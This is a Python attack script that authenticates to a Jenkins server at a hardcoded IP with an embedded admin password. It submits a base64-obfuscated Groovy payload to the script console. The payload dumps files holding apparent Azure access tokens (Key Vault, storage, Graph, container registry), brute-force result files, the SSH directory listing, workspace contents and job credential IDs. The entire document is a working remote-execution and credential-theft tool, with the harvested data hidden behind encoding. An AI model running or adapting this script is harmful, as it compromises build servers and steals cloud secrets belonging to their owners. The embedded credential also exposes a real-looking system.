import urllib.request,urllib.parse,http.cookiejar,json,base64
print('MARIA')
B="http://4.205.35.122:8080"
AUTH="Basic "+base64.b64encode(b"admin:4ef2b65c60aa43a29a5f72e2269f4b83").decode()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.addheaders=[("User-Agent","curl/8.5.0"),("Authorization",AUTH)]
def get(u):
    x=op.open(urllib.request.Request(u),timeout=60); return x.status,x.read()
def post(u,d,hdr={}):
    r=urllib.request.Request(u,data=urllib.parse.urlencode(d).encode(),headers=hdr)
    x=op.open(r,timeout=240); return x.status,x.read()
s,b=get(B+"/crumbIssuer/api/json"); j=json.loads(b); hdr={j["crumbRequestField"]:j["crumb"]}
G=base64.b64decode("ZGVmIGhvbWU9bmV3IEZpbGUoJy92YXIvbGliL2plbmtpbnMnKQpbInRva19odHRwc19fX21hbmFnZW1lbnRfY29yZV93aW5kb3dzX25ldF8uanNvbiIsInRva19odHRwc19fX2FpX2F6dXJlX2NvbV8uanNvbiIsInRva19odHRwc19fX3N0b3JhZ2VfYXp1cmVfY29tXy5qc29uIiwidG9rX2h0dHBzX19fbWFuYWdlZGhzbV9henVyZV9uZXQuanNvbiIsInRva19odHRwc19fX2dyYXBoX21pY3Jvc29mdF9jb21fLmpzb24iLCJ0b2tfaHR0cHNfX19jb2duaXRpdmVzZXJ2aWNlc19henVyZV9jb21fLmpzb24iLCJ0b2tfaHR0cHNfX192YXVsdF9henVyZV9uZXQuanNvbiIsImFjcl90b2suanNvbiIsInRva19hY3IuanNvbiIsIi5vd25lciIsImJ2di50eHQiLCJiYWkudHh0IiwiYnJ1dGVfdi50eHQiLCJicnV0ZV9zdC50eHQiLCJic3QudHh0IiwiZnN0LnR4dCIsImJ2LnR4dCJdLmVhY2h7IG4tPiB0cnl7IGRlZiBmPW5ldyBGaWxlKGhvbWUsbik7IGlmKGYuZXhpc3RzKCkpeyBwcmludGxuICI9PT0gIituKyIgKCIrZi5sZW5ndGgoKSsiKSI7IHByaW50bG4gZi50ZXh0IH0gZWxzZSBwcmludGxuICI9PT0gTUlTU0lORyAiK24gfWNhdGNoKGUpe3ByaW50bG4gIkVSUiAiK24rIiAiK2V9IH0KcHJpbnRsbiAiPT09IFNTSERJUiI7IHRyeXsgbmV3IEZpbGUoaG9tZSwiLnNzaCIpLmxpc3RGaWxlcygpPy5lYWNoeyBwcmludGxuIGl0Lm5hbWUrIiAiK2l0Lmxlbmd0aCgpIH0gfWNhdGNoKGUpe30KcHJpbnRsbiAiPT09IFdPUktTUEFDRSI7IHRyeXsgbmV3IEZpbGUoaG9tZSwid29ya3NwYWNlIikuZWFjaERpcnsgZC0+IHByaW50bG4gIldTICIrZC5uYW1lOyBkLmVhY2hGaWxleyBmLT4gcHJpbnRsbiAiICAiK2YubmFtZSsiICIrKGYuaXNGaWxlKCk/Zi5sZW5ndGgoKToiRElSIikgfSB9IH1jYXRjaChlKXt9CnByaW50bG4gIj09PSBKT0JCSU5ESU5HIjsgdHJ5eyBuZXcgRmlsZShob21lLCJqb2JzIikuZWFjaERpcnsgZC0+IGRlZiBjPW5ldyBGaWxlKGQsImNvbmZpZy54bWwiKTsgaWYoYy5leGlzdHMoKSl7IGRlZiBtPShjLnRleHQ9fi8oP3MpPGNyZWRlbnRpYWxzSWQ+KC4qPyk8XC9jcmVkZW50aWFsc0lkPi8pOyBtLmVhY2h7IGEsYi0+IHByaW50bG4gZC5uYW1lKyIgY3JlZD0iK2IgfSB9IH0gfWNhdGNoKGUpe30K").decode()
s,b=post(B+"/scriptText",{"script":G},hdr)
print("SCRIPT",s,len(b)); print(b.decode("utf-8","replace")); print('END')
